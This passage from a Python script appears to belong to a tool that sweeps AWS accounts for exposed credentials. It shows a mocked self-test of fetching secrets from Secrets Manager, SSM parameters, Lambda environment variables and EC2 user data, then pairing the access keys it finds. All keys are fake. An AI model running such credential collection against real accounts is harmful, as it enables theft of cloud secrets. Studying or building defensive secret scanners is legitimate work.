        s5.add_response("list_functions", {"Functions": [{"FunctionName": "prod-api-handler"}]}, {"MaxItems": 50})
        s5.activate()
        budget = Budget()
        out = []
        rec = probe_account(cre, acct, budget, threading.Lock(), out)
        if not (rec.get("sts") or {}).get("match"):
            raise SystemExit("SELFTEST_STS_FAIL")
        if (rec.get("sm") or {}).get("n") != 2 or (rec.get("ssm") or {}).get("n") != 2:
            raise SystemExit("SELFTEST_BASE_FAIL %s" % json.dumps(rec)[:300])
        if not rec.get("cands"):
            raise SystemExit("SELFTEST_CANDS_FAIL")
        for st in (s1, s2, s3, s4, s5):
            st.deactivate()
        # fetch each type
        hits, pairs, flog, raw = [], [], [], []
        ctx = Ctx(acct, False)
        sk_v = "Ab1" * 13 + "A"
        for c in clients.values():
            pass
        # secret
        clients.pop("secretsmanager", None)
        sm = mk(cre, "secretsmanager")
        s6 = Stubber(sm)
        s6.add_response("get_secret_value", {"Name": "prod/aws/credentials",
                                             "SecretString": '{"aws_access_key_id":"AKIAQRSTUVWXYZABCDEF","aws_secret_access_key":"%s"}' % sk_v},
                        {"SecretId": "prod/aws/credentials", "VersionStage": "AWSCURRENT"})
        s6.activate()
        fetch_one(cre, budget, ctx, {"type": "secret", "acct": acct, "id": "prod/aws/credentials"}, hits, pairs, flog, raw)
        clients.pop("ssm", None)
        ssm = mk(cre, "ssm")
        s7 = Stubber(ssm)
        s7.add_response("get_parameter", {"Parameter": {"Name": "/prod/app/AWS_ACCESS_KEY_ID", "Value": "AWS_ACCESS_KEY_ID=AKIAABCDEFGHIJKLMNOP\nAWS_SECRET_ACCESS_KEY=%s" % sk_v}},
                       {"Name": "/prod/app/AWS_ACCESS_KEY_ID", "WithDecryption": True})
        s7.activate()
        fetch_one(cre, budget, ctx, {"type": "param", "acct": acct, "id": "/prod/app/AWS_ACCESS_KEY_ID"}, hits, pairs, flog, raw)
        clients.pop("lambda", None)
        lam = mk(cre, "lambda")
        s8 = Stubber(lam)
        s8.add_response("get_function_configuration", {"FunctionName": "prod-api-handler",
                                                       "Environment": {"Variables": {"OPENAI_API_KEY": "sk-" + "a" * 32}}},
                        {"FunctionName": "prod-api-handler"})
        s8.activate()
        fetch_one(cre, budget, ctx, {"type": "lambda", "acct": acct, "id": "prod-api-handler"}, hits, pairs, flog, raw)
        clients.pop("ec2", None)
        ec2 = mk(cre, "ec2")
        s9 = Stubber(ec2)
        s9.add_response("describe_instance_attribute", {"InstanceId": "i-0abc123",
                                                        "UserData": {"Value": base64.b64encode(b"export AWS_ACCESS_KEY_ID=AKIAQRSTUVWXYZABCDEF").decode()}},
                        {"InstanceId": "i-0abc123", "Attribute": "userData"})
        s9.activate()
        fetch_one(cre, budget, ctx, {"type": "ec2", "acct": acct, "id": "i-0abc123"}, hits, pairs, flog, raw)
        if len(pairs) < 2 or len(hits) < 2:
            raise SystemExit("SELFTEST_FETCH_FAIL pairs=%d hits=%d" % (len(pairs), len(hits)))
        if not all(f.get("ok") for f in flog):
            raise SystemExit("SELFTEST_FLOG_FAIL %s" % json.dumps(flog)[:300])
    finally:
        make_client = real


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else ""
    if cmd == "preflight":
        sys.exit(preflight())
    elif cmd == "selftest":
        sys.exit(selftest())
    elif cmd == "fire":
        sys.exit(fire())
    elif cmd == "probe2":
        sys.exit(probe2())
    elif cmd == "sum":
        sys.exit(sum_out())
    else:
        raise SystemExit("usage: runner_ctrlplane42_771823.py preflight|selftest|fire|sum")
